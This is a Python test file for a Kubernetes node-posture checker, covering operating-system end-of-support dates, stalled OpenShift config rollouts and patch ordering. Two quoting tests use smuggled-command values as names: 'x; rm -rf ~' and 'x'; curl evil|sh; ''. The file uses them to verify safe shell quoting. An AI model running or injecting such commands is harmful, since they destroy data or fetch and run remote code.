"""`posture nodes` on systems past their end, paused and stuck rollouts, and the order to patch in (G639)."""

from __future__ import annotations

import shlex
from datetime import UTC, date, datetime, timedelta
from typing import Any

import pytest

from kube_noob import node_fixes, node_os, nodes
from kube_noob.build import os_support
from kube_noob.yamlio import documents_from_objects

TODAY = date(2026, 12, 24)
RHCOS = "Red Hat Enterprise Linux CoreOS 9.6.20251015-1 (Plow)"
MCO = "machineconfiguration.openshift.io/"
OLD, NEW = "rendered-worker-0a", "rendered-worker-1b"
BEAT = datetime(2026, 12, 24, 6, 0, tzinfo=UTC)


def node(name: str = "n1", image: str = "Debian GNU/Linux 12 (bookworm)", **kw: Any) -> dict[str, Any]:
    info = {"kubeletVersion": kw.get("kubelet", "v1.37.4"), "containerRuntimeVersion": "containerd://2.3.4"}
    info |= {"operatingSystem": kw.get("system", "linux"), "osImage": image, "kernelVersion": kw.get("kernel", "6.1.0")}
    beat = [{"type": "Ready", "status": "True", "lastHeartbeatTime": f"{BEAT:%Y-%m-%dT%H:%M:%SZ}"}]
    meta = {"name": name, "labels": kw.get("labels", {}), "annotations": kw.get("annotations", {})}
    return {"apiVersion": "v1", "kind": "Node", "metadata": meta, "status": {"nodeInfo": info, "conditions": beat}}


def run(*objects: Any, today: date = TODAY, accept: Any = ()) -> dict[str, Any]:
    return nodes.report([("all.yaml", documents_from_objects(list(objects)))], (), accept, today=today)


def found(r: dict[str, Any], prefix: str = "") -> dict[str, dict[str, Any]]:
    return {f["id"]: f for f in r["findings"] if f["id"].startswith(prefix)}


def open_(r: dict[str, Any]) -> str:
    return "\n".join(x["what"] for x in r["notDetermined"])


# -- the operating system -------------------------------------------------------------------------------------------


@pytest.mark.parametrize(
    "image",
    [
        "Amazon Linux 2",
        "Debian GNU/Linux 11 (bullseye)",
        "Ubuntu 20.04.6 LTS",
        "CentOS Linux 7 (Core)",
        "CentOS Linux 8",
        "Fedora CoreOS 41.20241215.3.0",
        "SUSE Linux Enterprise Server 15 SP5",
        "openSUSE Leap 15.6",
        "Talos (v1.12.4)",
        "Talos (v1.5.0)",
        "CBL-Mariner/Linux",
        "Amazon Linux AMI 2018.03",
        "Alpine Linux v3.19",
        "Oracle Linux Server 7.9",
    ],
)
def test_a_system_past_its_end_is_a_finding(image: str) -> None:
    r = run(node(image=image))
    f = found(r)["os-support-ended"]
    assert (r["verdict"], f["severity"], f["nodes"]) == ("at-risk", "high", ["n1"])
    assert image in f["title"] and f["source"].startswith("https://")
    assert run(node(image=image), accept=[f["acceptAs"]])["verdict"] == "ok"


@pytest.mark.parametrize(
    "image",
    [
        "Debian GNU/Linux 12 (bookworm)",
        "Ubuntu 22.04.5 LTS",
        "Ubuntu 24.04 LTS",
        "Amazon Linux 2023.6.20241010",
        "Amazon Linux 2023",
        "Red Hat Enterprise Linux 9.4 (Plow)",
        "Rocky Linux 9.5 (Blue Onyx)",
        "AlmaLinux 9.5 (Teal Serval)",
        "SUSE Linux Enterprise Server 15 SP7",
        "SUSE Linux Micro 6.1",
        "SUSE Linux Enterprise Micro 5.5",
        "openSUSE Leap 16.0",
        "Alpine Linux v3.23",
        "CentOS Stream 9",
    ],
)
def test_a_supported_system_is_no_finding(image: str) -> None:
    r = run(node(image=image))
    assert not r["findings"] and "security updates" not in open_(r)


@pytest.mark.parametrize(
    "image",
    [
        "",
        "Container-Optimized OS from Google",
        "Bottlerocket OS 1.26.1 (aws-k8s-1.31)",
        "Flatcar Container Linux by Kinvolk 4081.2.0 (Oklo)",
        "Microsoft Azure Linux 3.0",
        "Talos (v1.14.8)",
        "Debian GNU/Linux trixie/sid",
        "Debian GNU/Linux 99",
        "Ubuntu 22.04 Pro FIPS",
        "NotDebian GNU/Linux 12",
        "Debian GNU/Linux 12 (bookworm) derivative",
        "Red Hat Enterprise Linux CoreOS-like 9",
        "Ubuntu 22.04\nUbuntu 24.04",
    ],
)
def test_a_system_without_a_known_end_is_not_fine(image: str) -> None:
    r = run(node(image=image))
    assert not r["findings"] and nodes.exit_code(r) == 5, image
    assert "security updates" in open_(r) or "does not name its operating system" in open_(r)


@pytest.mark.parametrize(
    ("image", "kernel", "ended"),
    [
        ("Windows Server 2022 Datacenter", "10.0.20348.2113", False),
        ("Windows Server 2019 Datacenter", "10.0.17763.6414", False),
        ("Windows Server Datacenter", "10.0.17763.1000", True),
        ("Windows Server Datacenter", "10.0.25398.1189", True),
        ("Windows Server Datacenter", "10.0.19042.1889", True),
        ("Windows Server 2025 Datacenter", "10.0.26100", False),
        ("Windows Server 2022 Datacenter", "10.0.99999.1", None),
        ("Windows Server 2022 Datacenter", "", None),
        ("Windows 11 Enterprise", "10.0.26100.1", None),
    ],
)
def test_windows_is_read_from_the_build(image: str, kernel: str, ended: bool | None) -> None:
    r = run(node(image=image, kernel=kernel, system="windows"))
    assert ("os-support-ended" in found(r)) is bool(ended)
    assert ("security updates" in open_(r)) is (ended is None)


def test_windows_server_2016_ends_in_january_2027() -> None:
    held = node(image="Windows Server 2016 Datacenter", kernel="10.0.14393.7428", system="windows")
    assert not found(run(held, today=date(2027, 1, 12)))
    assert "Extended Security Updates" in found(run(held, today=date(2027, 1, 13)))["os-support-ended"]["detail"]


@pytest.mark.parametrize(
    ("minor", "ended", "longer"),
    [(34, False, ""), (32, True, ""), (31, True, "goes on until 2027-02-25"), (29, True, "sells longer terms")],
)
def test_openshifts_own_system_is_judged_by_its_release(minor: int, ended: bool, longer: str) -> None:
    r = run(node(image=RHCOS, kubelet=f"v1.{minor}.6+abc1234"), accept=["rollout=not-said"])
    f = found(r).get("os-support-ended")
    assert (f is not None) is ended
    if f:
        assert f"OpenShift 4.{minor - 13}" in f["title"] and longer in f["detail"]
    assert "upstream support for Kubernetes" not in open_(r), "one answer for one set of updates"


def test_an_openshift_release_without_dates_is_open_and_upstreams_dates_come_back() -> None:
    r = run(node(image=RHCOS, kubelet="v1.18.6+abc1234"))
    assert "no dates are listed for kubelet 1.18" in open_(r) and "upstream support for Kubernetes 1.18" in open_(r)


def test_every_date_is_a_date_that_was_read_and_the_lists_age_together() -> None:
    assert {f for f, _ in os_support.SUPPORT} == set(os_support.SOURCES)
    r = run(node(), today=node_fixes.CHECKED + timedelta(days=node_fixes.FRESH_DAYS + 5))
    assert "last checked" in open_(r) and nodes.exit_code(r) == 5
    assert max(node_os.OPENSHIFT) + 13 <= max(node_fixes.SUPPORTED_UNTIL)


# -- the rollout ----------------------------------------------------------------------------------------------------


def worker(name: str = "w1", current: str = NEW, desired: str = "", state: str = "Done", **kw: Any) -> dict[str, Any]:
    held = {MCO + "currentConfig": current, MCO + "desiredConfig": desired or current, MCO + "state": state}
    labels = {"node-role.kubernetes.io/worker": "", **kw.get("labels", {})}
    return node(
        name, image=RHCOS, kubelet="v1.34.6+abc1234", labels=labels, annotations=held | kw.get("annotations", {})
    )


def pool(name: str = "worker", target: str = NEW, paused: Any = False, since: Any = None, **kw: Any) -> dict[str, Any]:
    conditions = [{"type": t, "status": "True"} for t in kw.get("bad", ())]
    if since:
        conditions.append({"type": "Updating", "status": "True", "lastTransitionTime": f"{since:%Y-%m-%dT%H:%M:%SZ}"})
    label = kw.get("label", f"node-role.kubernetes.io/{name}")
    selector = kw.get("selector", {"matchLabels": {label: ""}})
    spec = {"configuration": {"name": target}, "paused": paused, "nodeSelector": selector}
    status = {"machineCount": kw.get("machines", 3), "conditions": conditions}
    return {
        "apiVersion": "machineconfiguration.openshift.io/v1",
        "kind": "MachineConfigPool",
        "metadata": {"name": name},
        "spec": spec,
        "status": status,
    }


def test_a_node_on_what_its_pool_wants_is_fine() -> None:
    r = run(worker(), pool())
    assert not r["findings"] and "configuration" not in open_(r) and "pool" not in open_(r), open_(r)


def test_a_paused_pool_is_seen_though_every_node_says_it_is_up_to_date() -> None:
    held = [worker("w1", current=OLD), worker("w2", current=OLD), worker("w3")]
    f = found(run(*held, pool(paused=True)))["pool-paused"]
    assert f["nodes"] == ["w1", "w2"] and NEW in f["detail"] and '"paused":false' in f["fix"]
    r = run(*held, pool(paused=True), accept=[f"pool-paused=worker@{NEW}"])
    assert f["acceptAs"] == f"pool-paused=worker@{NEW}" and found(r)["pool-paused"]["accepted"]


def test_a_pools_name_is_quoted_in_the_command_to_paste() -> None:
    bad = pool("x; rm -rf ~", paused=True, label="node-role.kubernetes.io/worker")
    assert "machineconfigpool 'x; rm -rf ~' " in found(run(worker(current=OLD), bad))["pool-paused"]["fix"]


def test_a_paused_pool_with_nothing_waiting_is_a_note() -> None:
    r = run(worker(), pool(paused=True))
    assert not r["findings"] and "later fixes will not arrive" in str(r["notes"]) and "later fixes" not in open_(r)


def test_without_the_pools_the_annotations_prove_nothing() -> None:
    r = run(worker(current=OLD))
    assert not r["findings"] and "looks up to date by itself" in open_(r) and nodes.exit_code(r) == 5
    assert "none of the MachineConfigPools given takes this node" in open_(run(worker(), pool("infra")))


@pytest.mark.parametrize("state", ["Degraded", "Unreconcilable"])
def test_a_node_that_failed_is_a_finding_with_or_without_the_pool(state: str) -> None:
    held = worker(desired=NEW, current=OLD, state=state, annotations={MCO + "reason": "disk \x1b[31mfull"})
    for objects in ([held], [held, pool()], [worker(state=state), pool(paused=True)]):
        r = run(*objects)
        assert found(r)["node-config-failed"]["nodes"] == ["w1"]
        assert "\x1b" not in str(r) and "\x1b" not in nodes.text(r)
    assert "disk" in found(run(held))["node-config-failed"]["detail"]


@pytest.mark.parametrize("bad", ["NodeDegraded", "ImageBuildDegraded", "Degraded"])
def test_a_pool_that_stopped_is_stuck(bad: str) -> None:
    r = run(worker("w1", current=OLD), worker("w2"), pool(bad=[bad]))
    # No node of a pool can have an image that failed to build, whatever its annotations say.
    late = ["w1", "w2"] if bad == "ImageBuildDegraded" else ["w1"]
    assert found(r)["pool-stuck"]["nodes"] == late and bad in found(r)["pool-stuck"]["title"]


def test_a_pool_that_cannot_make_its_configuration_makes_its_nodes_look_fine() -> None:
    f = found(run(worker(), pool(bad=["RenderDegraded"])))["pool-cannot-render"]
    assert f["nodes"] == ["w1"]
    assert found(run(node(), pool(bad=["RenderDegraded"])))["pool-cannot-render"]["nodes"] == []


def test_an_update_that_runs_is_open_and_says_since_when() -> None:
    """`Updating` turns true when a node is cordoned, so it does not say when this rollout began."""
    r = run(worker(current=OLD), pool(since=BEAT - timedelta(days=9)), today=TODAY + timedelta(days=60))
    assert not found(r) and "since 2026-12-15 06:00 UTC, 9 day(s) before the export" in open_(r)
    r = run(worker(current=OLD), pool(since=BEAT - timedelta(hours=2)))
    assert "2026-12-24 04:00 UTC. Ask again" in open_(r)
    late = pool(since=BEAT)
    late["status"]["conditions"][0]["lastTransitionTime"] = "2026-12-24T09:00:00+05:00"
    assert "04:00 UTC" in open_(run(worker(current=OLD), late))


def test_how_a_node_gets_its_pool() -> None:
    infra = pool("infra", target=OLD, paused=True)
    both = worker(labels={"node-role.kubernetes.io/infra": ""})
    assert "pool-paused" in found(run(both, pool(), infra)), "a custom pool comes before worker"
    leader = worker(labels={"node-role.kubernetes.io/infra": "", "node-role.kubernetes.io/master": ""})
    assert not found(run(leader, pool(), infra, pool("master"))), "and master before a custom pool"
    two = worker(labels={"node-role.kubernetes.io/infra": "", "node-role.kubernetes.io/gpu": ""})
    f = found(run(two, pool(), infra, pool("gpu")))["node-in-two-pools"]
    assert "gpu, infra" in f["title"]
    assert "none of the" in open_(run(worker(), pool(selector={}))), "an empty selector takes no node"


@pytest.mark.parametrize(
    "broken",
    [
        {"selector": "all"},
        {"selector": {"matchExpressions": [{"key": "a", "operator": "Near"}]}},
        {"selector": {"matchExpressions": [{"key": "a", "operator": "In", "values": []}]}},
        {"selector": {"matchExpressions": [{"key": "a", "operator": "Exists", "values": ["b"]}]}},
        {"selector": {"matchExpressions": [{"operator": "Exists"}]}},
        {"target": ""},
        {"paused": "true"},
    ],
)
def test_a_pool_that_cannot_be_read_is_said(broken: dict[str, Any]) -> None:
    r = run(worker(current=OLD), pool(**broken))
    assert "MachineConfigPool worker cannot be read" in open_(r) and nodes.exit_code(r) != 0


def test_expressions_choose_nodes_as_labels_do() -> None:
    late = pool(paused=True, selector={"matchExpressions": [{"key": "tier", "operator": "In", "values": ["a", "b"]}]})
    assert "pool-paused" in found(run(worker(current=OLD, labels={"tier": "b"}), late))
    assert "none of the" in open_(run(worker(current=OLD, labels={"tier": "c"}), late))


def test_two_pools_of_one_name_are_not_one() -> None:
    assert "twice" in open_(run(worker(), pool(), pool(paused=True)))


@pytest.mark.parametrize("state", ["Working", "Rebooting", ""])
def test_a_node_that_is_not_done_is_open(state: str) -> None:
    assert "not reported that it is done" in open_(run(worker(state=state), pool()))


def built(image: str = "reg/os@sha256:aa", field: str = "currentImagePullSpec", of: str = "worker") -> dict[str, Any]:
    return {
        "apiVersion": "machineconfiguration.openshift.io/v1",
        "kind": "MachineOSConfig",
        "metadata": {"name": of},
        "spec": {"machineConfigPool": {"name": of}},
        "status": {field: image},
    }


def on(current: str | None, desired: str | None = None, **kw: Any) -> dict[str, Any]:
    """A worker with the image annotations; None leaves one out."""
    pair = {"currentImage": current, "desiredImage": current if desired is None else desired}
    return worker(annotations={MCO + k: v for k, v in pair.items() if v is not None}, **kw)


A, B = "reg/os@sha256:aa", "reg/os@sha256:bb"


@pytest.mark.parametrize("field", ["currentImagePullSpec", "currentImagePullspec"])
def test_an_image_built_in_the_cluster_is_compared_too(field: str) -> None:
    assert "image" not in open_(run(on(A), pool(bad=["Updated"]), built(field=field)))
    assert "no MachineOSConfig in the files" in open_(run(on(A), pool(bad=["Updated"])))
    assert "pool-paused" in found(run(on(A), pool(paused=True), built(B, field)))
    assert "pool-paused" in found(run(worker(), pool(paused=True), built(field=field))), (
        "it has not taken the image yet"
    )


@pytest.mark.parametrize("pair", [("", ""), (A, ""), ("", A), (A, B)])
def test_an_image_annotation_that_is_empty_or_differs_is_not_done(pair: tuple[str, str]) -> None:
    for image in (A, ""):
        r = run(on(*pair), pool(bad=["Updated"]), built(image))
        assert not found(r) and "is being updated" in open_(r)


def test_a_new_build_leaves_no_trace_on_the_nodes() -> None:
    r = run(on(A), pool(bad=["Updating"]), built())
    assert not found(r) and "An image can be under way" in open_(r)
    r = run(on(A), pool(bad=["ImageBuildDegraded", "Degraded"]), built())
    assert "ImageBuildDegraded" in found(r)["pool-stuck"]["title"]


def test_the_first_build_of_a_pool_is_seen_on_the_pool_alone() -> None:
    """No node has an image yet, and the documented export holds no MachineOSConfig."""
    r = run(worker(), pool(bad=["ImageBuildDegraded", "Degraded"]))
    assert "ImageBuildDegraded" in found(r)["pool-stuck"]["title"]
    first = pool(bad=["Updating"])
    first["status"]["conditions"][0]["message"] = "Pool is waiting for a new OS image build to start (mosc: worker)"
    assert "no MachineOSConfig in the files" in open_(run(worker(), first))


def test_two_answers_about_one_image_are_none() -> None:
    for second in (built(A), built(B)):
        r = run(on(A), pool(bad=["Updated"]), built(), second)
        assert "two MachineOSConfigs name one pool" in open_(r) and "no MachineOSConfig in the files" in open_(r)


def test_a_key_written_twice_in_the_image_is_none() -> None:
    docs = documents_from_objects([on(A), pool(bad=["Updated"]), built()])
    docs[2].duplicate_keys.append((("status", "currentImagePullSpec"), 3))
    r = nodes.report([("f", docs)], today=TODAY)
    assert "it cannot be read" in open_(r) and "no MachineOSConfig in the files" in open_(r)


@pytest.mark.parametrize("kind", [["ConfigMap"], {}, None, 7])
def test_an_object_of_no_kind_does_not_stop_the_report(kind: Any) -> None:
    r = run(node(image="Amazon Linux 2"), pod("p", "n1"), {"apiVersion": "v1", "kind": kind, "metadata": {"name": "x"}})
    assert nodes.exit_code(r) == 1 and len(r["patchFirst"]) == 1


def test_what_to_accept_is_quoted_for_the_shell() -> None:
    said = nodes.text(run(node(image="x'; curl evil|sh; '")))
    line = next(x for x in said.splitlines() if "--accept" in x)
    assert shlex.split(line.partition("--accept ")[2]) == ["os=x'; curl evil|sh; '"]


def test_a_cluster_without_the_operator_is_not_asked_about_it() -> None:
    r = run(node())
    assert r["verdict"] == "ok", open_(r)


def test_flatcar_says_it_waits_for_a_reboot() -> None:
    fl = "flatcar-linux-update.v1.flatcar-linux.net/"
    waits = {fl + "reboot-needed": "true", fl + "new-version": "4081.3.0"}
    r = run(node(annotations=waits))
    assert "after a reboot that is still to come" in open_(r) and "4081.3.0" in open_(r)
    f = found(run(node(annotations=waits | {fl + "reboot-paused": "true"})))["reboot-paused"]
    assert f["severity"] == "medium" and fl + "reboot-paused" in f["fix"]
    r = run(node(annotations={fl + "reboot-needed": "false", fl + "reboot-paused": "true"}))
    assert r["verdict"] == "ok" and "later updates will not take effect" in str(r["notes"])


# -- the order ------------------------------------------------------------------------------------------------------


def pod(name: str, on: str, app: str = "", **spec: Any) -> dict[str, Any]:
    meta = {"name": name, "namespace": "shop", "labels": {"app": app or name}}
    held = {"nodeName": on, "containers": [{"name": "c", "image": "i"}], **spec}
    return {"apiVersion": "v1", "kind": "Pod", "metadata": meta, "spec": held, "status": {"phase": "Running"}}


def service(app: str, kind: str = "LoadBalancer") -> dict[str, Any]:
    spec = {"type": kind, "selector": {"app": app}, "ports": [{"port": 80}]}
    return {"apiVersion": "v1", "kind": "Service", "metadata": {"name": app, "namespace": "shop"}, "spec": spec}


OPEN = {"containers": [{"name": "c", "image": "i", "securityContext": {"privileged": True}}]}


def order(r: dict[str, Any]) -> list[str]:
    return [x["node"] for x in r["patchFirst"]]


def test_the_node_an_attacker_reaches_first_is_first() -> None:
    held = [node(n, image="Amazon Linux 2") for n in ("a", "b", "c", "d")]
    pods = [pod("web", "c"), pod("tool", "b", **OPEN), pod("api", "d"), pod("job", "a")]
    r = run(*held, *pods, service("web"), service("api", "NodePort"))
    assert order(r) == ["c", "d", "b", "a"]
    top = r["patchFirst"][0]
    assert (top["podsReached"], top["podsWithAWayOut"], top["reachedPods"]) == (1, 0, ["shop/web"])
    said = nodes.text(r)
    assert "1. c: reachable from the internet, worst high" in said and "4. a: no way in from outside seen" in said


def test_severity_then_the_control_plane_decide_between_nodes_reached_alike() -> None:
    worse = node("z", kubelet="v1.37.4")
    worse["status"]["nodeInfo"]["containerRuntimeVersion"] = "containerd://2.3.0"
    control = node("y", image="Amazon Linux 2", labels={"node-role.kubernetes.io/control-plane": ""})
    held = [node("a", image="Amazon Linux 2"), control, worse]
    assert order(run(*held, *(pod(f"p-{n}", n) for n in "ayz"), service("none"))) == ["z", "y", "a"]


def test_only_nodes_with_something_against_them_are_ranked() -> None:
    r = run(node("a"), node("b", image="Amazon Linux 2"), pod("p", "a"), pod("q", "b"), service("p"))
    assert order(r) == ["b"]
    r = run(node("b", image="Amazon Linux 2"), pod("q", "b"), accept=["os-ended=Amazon Linux 2"])
    assert order(r) == []


def test_a_vendors_build_in_doubt_is_ranked_and_marked() -> None:
    held = node("a")
    held["status"]["nodeInfo"]["containerRuntimeVersion"] = "containerd://2.3.3-k3s1"
    r = run(held, pod("p", "a"), service("p"))
    assert order(r) == ["a"] and not r["patchFirst"][0]["settled"] and "not settled" in nodes.text(r)


def test_what_the_order_did_not_see_is_said() -> None:
    held = [node("a", image="Amazon Linux 2"), node("b", image="Amazon Linux 2")]
    r = run(*held, pod("p", "a"))
    seen = " ".join(r["patchFirstNotSeen"])
    assert "hold no Service" in seen and "no pod on b" in seen
    assert run(*held)["patchFirst"] == [] and "patch in this order" not in nodes.text(run(*held))


def test_a_deployment_in_the_files_does_not_hide_its_pods() -> None:
    p = pod("web-1", "a", "web")
    p["metadata"]["ownerReferences"] = [{"kind": "ReplicaSet", "name": "web", "controller": True}]
    template = {"metadata": {"labels": {"app": "web"}}, "spec": {"containers": [{"name": "c", "image": "i"}]}}
    owner = {"apiVersion": "apps/v1", "kind": "ReplicaSet", "metadata": {"name": "web", "namespace": "shop"}}
    owner["spec"] = {"selector": {"matchLabels": {"app": "web"}}, "template": template}
    r = run(node("a", image="Amazon Linux 2"), p, owner, service("web"))
    assert r["patchFirst"][0]["podsReached"] == 1


@pytest.mark.parametrize(
    "spec",
    [
        {"containers": [{"name": "c", "image": "i", "ports": [{"containerPort": 80, "hostPort": 80}]}]},
        {"hostNetwork": True, "containers": [{"name": "c", "image": "i", "ports": [{"containerPort": 80}]}]},
    ],
)
def test_a_port_on_the_node_itself_is_a_way_in(spec: dict[str, Any]) -> None:
    r = run(node("a", image="Amazon Linux 2"), pod("p", "a", **spec), service("other"))
    assert "nodes' network" in r["patchFirst"][0]["reachable"]


def test_a_finished_pod_is_not_on_the_node() -> None:
    done = pod("web", "a")
    done["status"]["phase"] = "Succeeded"
    r = run(node("a", image="Amazon Linux 2"), done, pod("p", "a"), service("web"))
    assert r["patchFirst"][0]["podsReached"] == 0 and r["patchFirst"][0]["pods"] == 1
